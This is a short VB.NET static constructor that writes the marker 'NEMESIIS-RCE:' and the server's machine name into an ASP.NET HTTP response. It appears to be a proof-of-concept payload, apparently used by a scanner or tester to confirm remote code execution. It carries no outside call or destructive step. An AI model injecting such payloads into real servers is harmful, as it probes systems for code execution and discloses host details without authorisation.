Shared Sub New
    Dim r = HttpContext.Current.Response
    r.Write("NEMESIIS-RCE:" & System.Environment.MachineName)
    r.End
End Sub
